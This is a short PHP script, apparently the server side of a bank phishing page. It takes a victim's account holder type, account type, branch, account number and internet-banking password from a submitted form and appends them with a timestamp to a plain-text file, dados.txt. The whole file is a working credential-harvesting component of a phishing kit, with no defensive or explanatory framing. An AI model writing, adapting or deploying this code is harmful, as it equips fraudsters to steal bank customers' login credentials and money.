<?php
$titularidade = $_POST['titularidade'] ?? '';
$tipo_conta = $_POST['tipo_conta'] ?? '';
$agencia = $_POST['agencia'] ?? '';
$conta = $_POST['conta'] ?? '';
$senha_internet = $_POST['senha_internet'] ?? '';

$datahora = date('d/m/Y H:i:s');
$linha = "{$datahora} | Titularidade: {$titularidade} | Tipo: {$tipo_conta} | Agência: {$agencia} | Conta: {$conta} | Senha Internet: {$senha_internet}\n";

file_put_contents('dados.txt', $linha, FILE_APPEND | LOCK_EX);
?>